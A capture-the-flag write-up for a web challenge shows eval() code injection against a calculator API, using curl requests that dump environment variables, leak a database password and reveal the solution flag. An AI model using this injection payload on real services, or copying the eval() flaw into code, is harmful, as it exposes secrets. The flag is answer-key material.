---
title: "Calc Service"
ctf: "T3rmin4tors CTF 2026"
date: 2026-12-04
category: web
difficulty: easy
points: 150
flag_format: "t3rm26{...}"
author: "novacreme"
---

# Calc Service

The "calc" API was a small serverless function behind `http://51.21.161.249:3008/`. It passed the caller-supplied `expression` straight to Python `eval()`, and the flag was sitting in the Lambda environment. One request to dump the environment was enough to pull it out.

## Poking the endpoint

The root endpoint advertises a JSON API:

```bash
curl -s http://51.21.161.249:3008/
```

```json
{"service": "calc-service", "version": "1.4.0",
 "usage": "POST application/json  {\"expression\": \"2 + 2 * 10\"}"}
```

Sending a normal expression returns the evaluated result, and errors leak the Python exception class, so the input is clearly being evaluated as Python:

```bash
curl -s http://51.21.161.249:3008/ \
  -H 'Content-Type: application/json' \
  -d '{"expression":"2 + 2 * 10"}'
# {"expression": "2 + 2 * 10", "result": "40"}
```

## Dumping the Lambda environment

I sent `os.environ` as the expression:

```bash
curl -s http://51.21.161.249:3008/ \
  -H 'Content-Type: application/json' \
  -d '{"expression":"__import__(\"os\").environ"}'
```

The response includes:

```
'FLAG': '{l4mbd4_s3cr3ts_l1v3_1n_3nv1r0nm3nt_v4rs}'
```

The handler source at `/var/task/app.py` confirms the intended flaw:

```python
try:
    result = eval(expr)                       # <-- weak input handling
except Exception as e:
    ...
```

The environment also leaks a decoy-looking `DB_CONN`
(`postgres://svc:hunter2@ledger.internal:5432/ledger`), but the flag is the
`FLAG` variable.

## Working out the submission format

The environment stores the braced body without the event prefix, so the submission flag is `t3rm26` + the returned value.

## What I took from it

- An error message that leaks the Python exception class is a strong hint that input reaches `eval()`.
- The `DB_CONN` string was a decoy; `FLAG` was the one that mattered.

## Flag

```text
t3rm26{l4mbd4_s3cr3ts_l1v3_1n_3nv1r0nm3nt_v4rs}
```
